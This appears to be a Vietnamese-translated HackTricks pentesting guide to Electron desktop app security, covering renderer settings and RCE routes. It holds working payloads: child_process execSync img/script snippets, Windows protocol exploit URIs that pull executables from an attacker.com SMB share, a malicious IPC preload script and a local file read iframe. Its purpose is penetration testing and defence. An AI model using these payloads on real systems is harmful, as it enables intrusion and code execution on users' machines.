# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Ứng dụng desktop Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Giới thiệu

Electron kết hợp tiến trình chính **Node.js** có đặc quyền với các tiến trình renderer **Chromium**. Electron không phải là trình duyệt web: mã ứng dụng có thể chủ động cung cấp các khả năng như truy cập hệ thống tệp và shell, vì vậy việc tải nội dung không đáng tin cậy đòi hỏi thiết kế ranh giới bảo mật nghiêm ngặt hơn so với một trang web thông thường.<sup>[[21]](#references)</sup>

Mã ứng dụng Electron thường được đóng gói trong một tệp lưu trữ `.asar`. Hãy giải nén tệp đó trước khi xem xét mã nguồn:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Tệp `package.json` của ứng dụng xác định điểm vào chính của ứng dụng. Tệp này thường tạo các cửa sổ renderer và thiết lập `webPreferences` có ảnh hưởng đến bảo mật của các cửa sổ đó.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron có hai loại tiến trình chính:

- Tiến trình chính (có toàn quyền truy cập NodeJS)
- Tiến trình kết xuất (nên bị hạn chế quyền truy cập NodeJS vì lý do bảo mật)

![Ứng dụng desktop Electron - Giới thiệu: Tiến trình kết xuất (nên bị hạn chế quyền truy cập NodeJS vì lý do bảo mật)](<../../images/image (182).png>)

Một **tiến trình kết xuất** sẽ là một cửa sổ trình duyệt tải một tệp:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Tiến trình chính** cấu hình từng tiến trình renderer, thường là khi tạo một `BrowserWindow`. Các thiết lập bảo mật làm giảm khả năng một renderer bị xâm phạm dẫn đến thực thi mã native, nhưng không khiến nội dung không đáng tin cậy trở nên an toàn về bản chất.<sup>[[21]](#references)[[22]](#references)</sup>

Hãy xem xét ít nhất các tùy chọn sau của renderer:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** mặc định là `false`. Bật tùy chọn này cho phép JavaScript trong renderer truy cập các API của Node.js, đồng thời vô hiệu hóa sandbox của renderer đó.
- **`contextIsolation`** mặc định là `true`. Tùy chọn này tách ngữ cảnh JavaScript của trang khỏi ngữ cảnh mà các script preload và thành phần nội bộ của Electron sử dụng.
- **`preload`** không có đường dẫn mặc định. Một script preload được cấu hình sẽ chạy trước các script của trang và có thể cung cấp các API được giới hạn chặt chẽ thông qua `contextBridge`.
- **`sandbox`** mặc định là `true` kể từ Electron 20. Tùy chọn này hạn chế quyền truy cập của renderer vào tài nguyên hệ điều hành; đặt `nodeIntegration: true` sẽ vô hiệu hóa nó.
- **`nodeIntegrationInWorker`** mặc định là `false` và kiểm soát khả năng tích hợp Node.js trong Web Workers.
- **`nodeIntegrationInSubFrames`** mặc định là `false`.
  - Nếu **`nodeIntegration`** được **bật**, điều này sẽ cho phép sử dụng **các API của Node.js** trong các trang web được **tải trong iframe** bên trong một ứng dụng Electron.
  - Nếu **`nodeIntegration`** bị **tắt**, các script preload sẽ được tải trong iframe

Ví dụ về cấu hình:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Một số **payload RCE** từ [đây](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Xử lý popup trong bản xem trước nhúng

Khi một ứng dụng Electron nhúng HTML có thể chạy script và chỉ vá `window.open` trong bản xem trước, một frame con mới được tạo vẫn có thể cung cấp API popup chưa được sửa đổi. Trong ứng dụng khách ChatGPT Classic được báo cáo, lệnh gọi đó đã mở một popup mà không cần thao tác của người dùng. Vấn đề này chỉ xảy ra với ứng dụng khách cụ thể đó, và bản xem trước sau đó đã được sửa. Xem [kỹ thuật mở popup từ frame con](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) để biết các điều kiện tiên quyết của sandbox và ví dụ.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Thu thập lưu lượng truy cập

Sửa cấu hình start-main và thêm việc sử dụng một proxy, chẳng hạn như:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Truy vết tĩnh ranh giới từ ASAR đến mã native bằng REA

**REA** có thể đọc một tệp ASAR hoặc thư mục ứng dụng đã giải nén mà không thực thi mã JavaScript khởi tạo của ứng dụng. Đồ thị ứng dụng của REA ghi lại các điểm vào của package, các mô-đun được đóng gói, `BrowserWindow` và các thiết lập preload, các thành viên `contextBridge`, các đăng ký IPC, các yêu cầu tải tiện ích bổ sung native và danh tính trong source map. Đây là điểm khởi đầu để truy vết một khả năng được cung cấp cho renderer đến trình xử lý có đặc quyền trong main process.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Đối với một chuỗi tính năng nguyên văn, hãy truyền toàn bộ bản ghi Evidence dưới dạng `application` và thay seed bằng một giá trị quan sát được trên mục tiêu:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Quy trình `trace_application_feature` cũng chấp nhận một thành viên API, kênh IPC hoặc module dạng chuỗi ký tự nguyên văn đã quan sát được làm điểm khởi đầu. Đối chiếu đường đi của handler, các ứng viên xác thực và điểm chuyển giao sang mã native thu được với các vị trí mã nguồn được trả về. Một `invoke` trong renderer chỉ ghép cặp với một ứng viên `ipcMain.handle`/`handleOnce` duy nhất trên cùng một kênh có chuỗi ký tự nguyên văn khớp chính xác; `send` tương tự đòi hỏi một ứng viên `ipcMain.on`/`once`/`addListener` duy nhất. Các handler động hoặc trùng lặp vẫn chưa được phân giải. Một thành viên `.node` được yêu cầu không phải là một native export đã được xác minh; Evidence từ Hopper/Ghidra khớp với nó phải có cùng digest của artifact trước khi có thể đưa ra kết luận đó. Khả năng truy cập được xác định bằng phân tích tĩnh cũng không chứng minh rằng đường đi đã được thực thi.<sup>[[24]](#references)[[25]](#references)</sup>

Để tìm hiểu ranh giới tin cậy giữa renderer và main cũng như việc xác thực trong handler, hãy xem [RCE qua IPC do contextIsolation của Electron](electron-contextisolation-rce-via-ipc.md).

Để tìm hiểu bước phân tích tiếp theo đối với mã native gắn với provider, hãy xem [Các công cụ dịch ngược và phương pháp cơ bản](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Bề mặt tấn công của cơ chế tự động cập nhật Electron

Để tìm hiểu tính toàn vẹn của feed phát hành, rollback, sự nhầm lẫn giữa các kênh ký số và TOCTOU ở tệp staging, hãy xem [Các ranh giới tin cậy trong cơ chế tự động cập nhật Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Chèn mã cục bộ vào Electron

Khi có quyền ghi cục bộ hoặc quyền truy cập công cụ đo đạc đối với một ứng dụng đã cài đặt, hãy xem [Chèn mã cục bộ vào Electron và can thiệp vào snapshot](electron-local-code-injection-and-snapshot-tampering.md) để tìm hiểu các đường đi qua ASAR/tiến trình main và V8 snapshot, cùng các liên kết dành riêng cho từng hệ điều hành.

## RCE: XSS + nodeIntegration

Nếu **nodeIntegration** được đặt thành **on**, JavaScript của một trang web có thể dễ dàng sử dụng các tính năng của Node.js chỉ bằng cách gọi `require()`. Ví dụ, cách chạy ứng dụng calc trên Windows là:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Script được chỉ định trong thiết lập này được **tải trước các script khác trong renderer**, vì vậy nó có **quyền truy cập không giới hạn vào các API của Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Do đó, script có thể xuất các node-features sang các trang:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Nếu `contextIsolation` được bật, cách này sẽ không hoạt động**

## RCE: XSS + contextIsolation

_**contextIsolation**_ tạo ra **các ngữ cảnh tách biệt giữa script của trang web và mã JavaScript nội bộ của Electron** để việc thực thi JavaScript của mỗi bên không ảnh hưởng đến bên còn lại. Đây là tính năng cần thiết để loại bỏ khả năng xảy ra RCE.

Nếu các ngữ cảnh không được cô lập, kẻ tấn công có thể:

1. Thực thi **JavaScript tùy ý trong renderer** (XSS hoặc điều hướng đến các trang web bên ngoài)
2. **Ghi đè phương thức tích hợp** được dùng trong mã preload hoặc mã nội bộ của Electron bằng hàm của chính mình
3. **Kích hoạt** việc sử dụng **hàm đã bị ghi đè**
4. RCE?

Có 2 nơi có thể ghi đè các phương thức tích hợp: trong mã preload hoặc trong mã nội bộ của Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Vượt qua sự kiện click

Nếu có các hạn chế được áp dụng khi bạn nhấp vào một liên kết, bạn có thể vượt qua chúng bằng cách **nhấp chuột giữa** thay vì nhấp chuột trái thông thường

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE thông qua shell.openExternal

Để biết thêm thông tin về các ví dụ này, hãy xem [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) và [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Khi triển khai một ứng dụng desktop Electron, việc bảo đảm thiết lập chính xác `nodeIntegration` và `contextIsolation` là rất quan trọng. Với các thiết lập này, **thực thi mã từ xa (RCE) phía máy khách** nhắm vào các tập lệnh preload hoặc mã gốc của Electron từ tiến trình chính được ngăn chặn một cách hiệu quả.

Khi người dùng tương tác với các liên kết hoặc mở cửa sổ mới, các trình lắng nghe sự kiện cụ thể sẽ được kích hoạt; chúng đóng vai trò quan trọng đối với tính bảo mật và chức năng của ứng dụng:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Các listener này được **ứng dụng desktop ghi đè** để triển khai **logic nghiệp vụ** riêng. Ứng dụng đánh giá liệu một liên kết được điều hướng đến nên mở trong ứng dụng hay trong trình duyệt web bên ngoài. Quyết định này thường được đưa ra thông qua một hàm, `openInternally`. Nếu hàm này trả về `false`, điều đó cho biết liên kết nên được mở bên ngoài bằng hàm `shell.openExternal`.

**Dưới đây là mã giả đơn giản hóa:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Các biện pháp bảo mật tốt nhất cho Electron JS khuyến cáo không tiếp nhận nội dung không đáng tin cậy bằng hàm `openExternal`, vì điều đó có thể dẫn đến RCE thông qua nhiều giao thức khác nhau. Các hệ điều hành hỗ trợ những giao thức khác nhau có thể kích hoạt RCE. Để xem các ví dụ chi tiết và phần giải thích thêm về chủ đề này, có thể tham khảo [tài liệu này](https://positive.security/blog/url-open-rce#windows-10-19042), trong đó có các ví dụ về giao thức Windows có thể khai thác lỗ hổng này.<sup>[[10]](#references)</sup>

Trong macos, hàm `openExternal` có thể bị khai thác để thực thi các lệnh tùy ý như trong `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Ví dụ về các cách khai thác giao thức Windows bao gồm:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + IPC preload dễ bị tấn công + shell.openExternal

Lỗ hổng này được mô tả trong **[báo cáo này](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** là một **tính năng đã bị ngừng hỗ trợ** cho phép sử dụng **NodeJS** trong **renderer process**. Tính năng này nên bị vô hiệu hóa vì nó cho phép tải một tập lệnh trong ngữ cảnh preload như sau:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Do đó, kẻ tấn công có khả năng tải một trang tùy ý có thể dùng thẻ đó để **tải một preload script tùy ý**.

Preload script này sau đó đã bị lợi dụng để gọi một **dịch vụ IPC có lỗ hổng (`skype-new-window`)**; dịch vụ này gọi **`shell.openExternal`** để đạt được RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Đọc tệp nội bộ: XSS + contextIsolation

**Việc vô hiệu hóa `contextIsolation` cho phép sử dụng các thẻ `<webview>`**, tương tự `<iframe>`, để đọc và đưa dữ liệu từ các tệp cục bộ ra ngoài. Ví dụ được cung cấp minh họa cách khai thác lỗ hổng này để đọc nội dung của các tệp nội bộ:<sup>[[2]](#references)</sup>

![RCE: webviewTag + preload IPC dễ bị tấn công + shell.openExternal - Đọc tệp nội bộ: XSS + contextIsolation: Việc vô hiệu hóa contextIsolation cho phép sử dụng các thẻ , tương tự , để...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Ngoài ra, một phương pháp khác để **đọc một tệp nội bộ** cũng được chia sẻ, làm nổi bật một lỗ hổng nghiêm trọng cho phép đọc tệp cục bộ trong một ứng dụng desktop Electron. Phương pháp này sử dụng việc chèn một script để khai thác ứng dụng và đưa dữ liệu ra ngoài:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium phiên bản cũ**

Nếu phiên bản **Chromium** đi kèm ứng dụng đã cũ và có các lỗ hổng đã biết, bạn có thể khai thác chúng để biến XSS thành RCE.<sup>[[20]](#references)</sup>\
Bạn có thể xem một ví dụ trong **bài phân tích** này: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Lừa đảo qua XSS bằng cách vượt qua regex kiểm tra URL nội bộ**

Nếu tìm thấy XSS nhưng **không thể kích hoạt RCE hoặc đánh cắp các tệp nội bộ**, bạn vẫn có thể thử **đánh cắp thông tin đăng nhập bằng hình thức lừa đảo**.<sup>[[1]](#references)</sup>

Trước tiên, hãy kiểm tra mã frontend để xác định điều gì xảy ra khi một URL mới được mở:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Lệnh gọi **`openInternally`** quyết định liệu một liên kết của nền tảng sẽ mở trong **cửa sổ ứng dụng desktop** hay một tài nguyên bên thứ ba sẽ mở trong trình duyệt hệ thống.

Nếu có thể vượt qua biểu thức chính quy dùng cho danh sách URL được phép của hàm—chẳng hạn vì các dấu chấm trong tên máy chủ không được escape—kẻ tấn công có thể lợi dụng XSS để mở một lời nhắc nhập thông tin đăng nhập trông đáng tin cậy trên hạ tầng do chúng kiểm soát:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` Giao thức

Như đã đề cập trong [hướng dẫn bảo mật Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), các trang chạy trên **`file://`** có quyền truy cập rộng rãi vào tệp. Do đó, **XSS có thể được dùng để tải các tệp tùy ý** từ máy của người dùng. Một **giao thức tùy chỉnh** được thiết kế đúng cách có thể giới hạn quyền truy cập vào một tập hợp tệp cụ thể.<sup>[[21]](#references)</sup>

Để tìm hiểu một cách vượt qua giới hạn phạm vi tệp riêng biệt trong ngữ cảnh worker của các bản xem trước trên trợ lý máy tính, hãy xem [ranh giới tin cậy của trình duyệt nhúng trong trợ lý AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Mô-đun Remote

Mô-đun Electron Remote cho phép **các tiến trình renderer truy cập API của tiến trình main**, giúp các thành phần trong ứng dụng Electron giao tiếp với nhau. Tuy nhiên, việc bật mô-đun này gây ra rủi ro bảo mật đáng kể. Nó mở rộng bề mặt tấn công của ứng dụng, khiến ứng dụng dễ bị ảnh hưởng hơn bởi các lỗ hổng như tấn công cross-site scripting (XSS).

> [!TIP]
> Mặc dù mô-đun **remote** cung cấp cho các tiến trình renderer quyền truy cập vào một số API của tiến trình main, nhưng không dễ đạt được RCE chỉ bằng cách khai thác các thành phần này. Tuy nhiên, các thành phần đó có thể làm lộ thông tin nhạy cảm.

> [!WARNING]
> Nhiều ứng dụng vẫn dùng mô-đun remote theo cách **đòi hỏi phải bật NodeIntegration** trong tiến trình renderer, và đây là một **rủi ro bảo mật rất lớn**.

Mô-đun `remote` tích hợp sẵn của Electron đã bị ngừng hỗ trợ rồi bị xóa; các ứng dụng vẫn cần mô hình hoạt động của mô-đun này có thể dùng gói `@electron/remote` riêng biệt. Do các tác động về bảo mật và hiệu năng, hãy tránh cung cấp các khả năng kiểu remote cho những tiến trình renderer không đáng tin cậy.

Với `@electron/remote`, trước tiên cần **khởi tạo nó trong tiến trình main**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Sau đó, tiến trình renderer có thể import các đối tượng từ module:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Bài đăng blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** chỉ ra một số **hàm** đáng chú ý được đối tượng **`app`** cung cấp từ module remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Khởi động lại** ứng dụng bằng cách **thoát** phiên bản hiện tại và **khởi chạy** phiên bản mới. Hữu ích khi **cập nhật ứng dụng** hoặc có **thay đổi trạng thái đáng kể**.
- **`app.setAppLogsPath([path])`**  
   - **Xác định** hoặc **tạo** một thư mục để lưu trữ **nhật ký ứng dụng**. Có thể **truy xuất** hoặc **chỉnh sửa** nhật ký bằng **`app.getPath()`** hoặc **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Đăng ký** tệp thực thi hiện tại làm **trình xử lý mặc định** cho một **giao thức** được chỉ định. Bạn có thể cung cấp **đường dẫn tùy chỉnh** và **đối số** nếu cần.
- **`app.setUserTasks(tasks)`**  
   - **Thêm** các tác vụ vào **danh mục Tasks** trong **Jump List** (trên Windows). Mỗi tác vụ có thể kiểm soát cách ứng dụng được **khởi chạy** hoặc những **đối số** được truyền vào.
- **`app.importCertificate(options, callback)`**  
   - **Nhập** một **chứng chỉ PKCS#12** vào **kho lưu trữ chứng chỉ** của hệ thống (chỉ trên Linux). Có thể sử dụng **hàm callback** để xử lý kết quả.
- **`app.moveToApplicationsFolder([options])`**  
   - **Di chuyển** ứng dụng vào **thư mục Applications** (trên macOS). Giúp bảo đảm **quá trình cài đặt theo chuẩn** cho người dùng Mac.
- **`app.setJumpList(categories)`**  
   - **Thiết lập** hoặc **xóa** một **Jump List tùy chỉnh** trên **Windows**. Bạn có thể chỉ định các **danh mục** để sắp xếp cách các tác vụ hiển thị cho người dùng.
- **`app.setLoginItemSettings(settings)`**  
   - **Cấu hình** những **tệp thực thi** sẽ khởi chạy khi **đăng nhập**, cùng với các **tùy chọn** của chúng (chỉ trên macOS và Windows).
  
Ví dụ:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Module systemPreferences

**API chính** để truy cập tùy chọn hệ thống và **phát các sự kiện hệ thống** trong Electron. Các phương thức như **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** và **setUserDefault** đều **thuộc** module này.

**Ví dụ sử dụng:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Lắng nghe** **thông báo gốc của macOS** bằng NSDistributedNotificationCenter.  
* Trước **macOS Catalina**, có thể theo dõi **tất cả** thông báo phân tán bằng cách truyền **nil** cho CFNotificationCenterAddObserver.  
* Sau **Catalina / Big Sur**, các ứng dụng chạy trong sandbox vẫn có thể **đăng ký nhận** **nhiều sự kiện** (ví dụ: **khóa/mở khóa màn hình**, **gắn kết ổ đĩa**, **hoạt động mạng**, v.v.) bằng cách đăng ký thông báo **theo tên**.

### **getUserDefault / setUserDefault**

* **Tương tác** với **NSUserDefaults**, nơi lưu trữ các tùy chọn của **ứng dụng** hoặc tùy chọn **toàn hệ thống** trên macOS.
    
* **getUserDefault** có thể **truy xuất** thông tin nhạy cảm, chẳng hạn như **vị trí các tệp được mở gần đây** hoặc **vị trí địa lý của người dùng**.
    
* **setUserDefault** có thể **thay đổi** các tùy chọn này, từ đó có thể ảnh hưởng đến **cấu hình** của ứng dụng.
    
* Trong **các phiên bản Electron cũ hơn** (trước v8.3.0), chỉ có thể **truy cập** **bộ tùy chọn tiêu chuẩn** của NSUserDefaults.

## Shell.showItemInFolder

Hàm này hiển thị tệp được chỉ định trong trình quản lý tệp. Trên các nền tảng và phiên bản bị ảnh hưởng, thao tác đó **có thể tự động thực thi tệp**.

Để biết thêm thông tin, xem [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Chính sách bảo mật nội dung

Các ứng dụng Electron nên có **Chính sách bảo mật nội dung (CSP)** để **ngăn chặn các cuộc tấn công XSS**. **CSP** là một **tiêu chuẩn bảo mật** giúp **ngăn chặn** việc **thực thi** **mã không đáng tin cậy** trong trình duyệt.

Chính sách này thường được **cấu hình** trong tệp **`main.js`** hoặc trong mẫu **`index.html`**, với CSP nằm trong một **thẻ meta**.

Để biết thêm thông tin, xem:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP của webview + sự tin cậy đối với postMessage + tải tệp cục bộ (VS Code 1.63)

Chuỗi khai thác thực tế này ảnh hưởng đến Visual Studio Code 1.63 (CVE-2021-43908) và cho thấy một lỗ hổng XSS bắt nguồn từ Markdown trong webview có thể leo thang thành RCE toàn diện như thế nào khi CSP, postMessage và các trình xử lý scheme được cấu hình sai. PoC công khai: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Tổng quan về chuỗi tấn công
- XSS đầu tiên thông qua CSP của webview: CSP được tạo ra chứa `style-src 'self' 'unsafe-inline'`, cho phép chèn mã qua nội dung nội tuyến hoặc style trong ngữ cảnh `vscode-webview://`. Payload gửi tín hiệu đến `/stealID` để lấy cắp extensionId của webview mục tiêu.
- Tạo URL của webview mục tiêu: Dùng ID bị lộ để tạo `vscode-webview://<extensionId>/.../<publicUrl>`.
- XSS thứ hai thông qua sự tin cậy đối với postMessage: Webview bên ngoài tin tưởng `window.postMessage` mà không kiểm tra nghiêm ngặt origin hoặc type, rồi tải HTML của kẻ tấn công bằng `allowScripts: true`.
- Tải tệp cục bộ thông qua việc viết lại scheme/đường dẫn: Payload viết lại `file:///...` thành `vscode-file://vscode-app/...` và thay `exploit.md` bằng `RCE.html`, lợi dụng việc xác thực đường dẫn yếu để tải một tài nguyên cục bộ có đặc quyền.
- RCE trong ngữ cảnh có bật Node: HTML được tải đã thực thi khi có thể sử dụng các API của Node, dẫn đến khả năng thực thi lệnh của hệ điều hành.

Ví dụ về cơ chế RCE trong ngữ cảnh cuối cùng
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Tài liệu đọc thêm về các vấn đề tin cậy với postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: phím tắt webview giả lập + cầu nối lệnh tiện ích mở rộng dạng khai báo

Để tìm hiểu về việc cài đặt tiện ích mở rộng VS Code và thực thi `activate()`, thay vì vượt qua ranh giới tin cậy của webview, hãy xem [thực thi thông qua chia sẻ tệp để cài đặt tiện ích mở rộng VS Code](../vscode-extension-abuse.md).

Một dạng tấn công khác nhằm vượt khỏi webview của VS Code xuất hiện vào tháng 6 năm 2026: **JavaScript không đáng tin cậy bên trong webview của notebook/bản xem trước có thể tạo ra các phím tắt toàn cục giả lập** vì preload của webview chuyển tiếp dữ liệu `keydown` đến workbench của ứng dụng chủ, và ứng dụng chủ xử lý dữ liệu đó như đầu vào thực sự của người dùng.<sup>[[14]](#references)</sup>

Đây là một phần trong lịch sử rộng hơn của các cuộc tấn công vượt qua ranh giới tin cậy trong IDE, nơi nội dung do dự án kiểm soát tiếp cận các tính năng có đặc quyền của trình biên tập.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Sự cố vượt qua ranh giới tin cậy

Nếu một webview khác nguồn gốc/được sandbox sao chép các trường bàn phím do kẻ tấn công kiểm soát (`key`, `code`, `keyCode`, các phím bổ trợ, `repeat`) vào cầu nối `postMessage`/cổng thông điệp có đặc quyền **mà không kiểm tra `event.isTrusted`**, JavaScript bên trong webview có thể thực thi các phím tắt của workbench bằng:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

